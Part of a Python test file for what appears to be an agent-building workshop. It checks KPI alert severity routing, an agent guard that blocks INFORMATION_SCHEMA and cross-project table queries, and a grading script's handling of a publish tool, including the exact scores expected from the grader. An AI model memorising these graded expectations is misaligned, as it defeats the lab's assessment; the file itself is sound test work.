                ("drop 999999%", "critical", 999999),
                ("drop 25%", "warning", 25),
                ("drop 25 %", "warning", 25),
                ("drop 25\t%", "warning", 25),
                ("drop 15%", "warning", 15),
                ("drop 10%", "warning", 10),
                ("drop 8%", "normal", 8),
                ("revenue +2%", "normal", 0),
                ("revenue 50%", "normal", 0),
                ("CRITICAL: revenue +2%", "critical", 0),
                ("WARNING: revenue +2%", "warning", 0),
            )
            for alert_text, want_route, want_pct in routing_cases:
                ev = l01_4_mod.classify_kpi_anomaly(alert_text, None)
                assert ev.actions.route == want_route, (alert_text, ev.actions.route, want_route)
                assert f"severity={want_route};drop_pct={want_pct};" in ev.output, (alert_text, ev.output)
                assert ev.actions.state_delta["drop_pct"] == want_pct, (alert_text, ev.actions.state_delta)
        finally:
            l01_4_mod.configure_clients()


def test_l06_1_spy_preserves_publish_tool_schema_and_blocks_information_schema(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Live regression guard: grade.py spy preserves FunctionTool declaration name/params & agent blocks INFORMATION_SCHEMA."""
    l06_dir = WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow"
    agent_mod = _load_module("_test_l06_1_agent_live_reg", l06_dir / "agent.py")
    grade_mod = _load_module("_test_l06_1_grade_live_reg", l06_dir / "grade.py")

    # 1. INFORMATION_SCHEMA and cross-project 3-part FQNs fail closed without calling Dataplex
    monkeypatch.setenv("GOOGLE_CLOUD_PROJECT", "demo-live-proj")
    agent_mod.configure_clients(catalog_client=None)
    for bad_fqn in (
        "adk_workshop.INFORMATION_SCHEMA.COLUMNS",
        "adk_workshop.information_schema.tables",
        "other-project.adk_workshop.thelook_orders_copy",
    ):
        aspects = agent_mod._fetch_catalog_aspects(bad_fqn)
        assert agent_mod.is_table_sensitive(aspects) is True, (bad_fqn, aspects)
        ctx = SimpleNamespace(state={})
        verdict = agent_mod.guard_before_tool(
            SimpleNamespace(name="run_governed_kpi_query"),
            {"table_fqn": bad_fqn, "sql": f"SELECT * FROM `{bad_fqn}` LIMIT 1"},
            ctx,
        )
        assert verdict is not None and verdict.get("blocked") is True, (bad_fqn, verdict)

    # 2. During grade.py R4 spy wrapping, publish_daily_kpi_brief keeps its exact Gemini FunctionDeclaration
    observed_decls: list[tuple[str, str, set[str]]] = []
    cfg = AdkLabConfig.from_env(workshop_root=WORKSHOP_DIR)
    prev_agent = sys.modules.get("agent")
    sys.modules["agent"] = agent_mod
    try:
        orig_cycle = _load_module("_test_l06_1_sol_live_reg", l06_dir / "solution.py")

        async def _probe_cycle(offline: bool = True) -> dict[str, Any]:
            for llm_node in grade_mod._collect_capstone_llm_agents(agent_mod):
                for tool_obj in getattr(llm_node, "tools", None) or ():
                    if getattr(tool_obj, "name", "") == "publish_daily_kpi_brief":
                        decl = tool_obj._get_declaration()
                        schema_props = (
                            (getattr(decl, "parameters_json_schema", None) or {}).get("properties")
                            or (getattr(getattr(decl, "parameters", None), "properties", None) or {})
                        )
                        observed_decls.append((tool_obj.func.__name__, decl.name if decl else "", set(schema_props)))
            return await orig_cycle.run_resumable_capstone_cycle(offline=offline)

        probe_mod = SimpleNamespace(
            check_catalog_policy=orig_cycle.check_catalog_policy,
            check_readonly_sql=orig_cycle.check_readonly_sql,
            mask_with_dlp=orig_cycle.mask_with_dlp,
            run_resumable_capstone_cycle=_probe_cycle,
        )
        with offline_mode_context(True):
            r4, r5 = grade_mod._grade_r4_and_r5_cycle(probe_mod, agent_mod, cfg, offline=True)
    finally:
        if prev_agent is None:
            sys.modules.pop("agent", None)
        else:
            sys.modules["agent"] = prev_agent

    assert r4[0] == 20 and r5[0] == 20, (r4, r5)
    assert observed_decls, "Expected publish_daily_kpi_brief declaration to be observed while wrapped"
    for fn_name, decl_name, param_names in observed_decls:
        assert fn_name == "publish_daily_kpi_brief", fn_name
        assert decl_name == "publish_daily_kpi_brief", decl_name
        assert {"headline", "summary"}.issubset(param_names), param_names
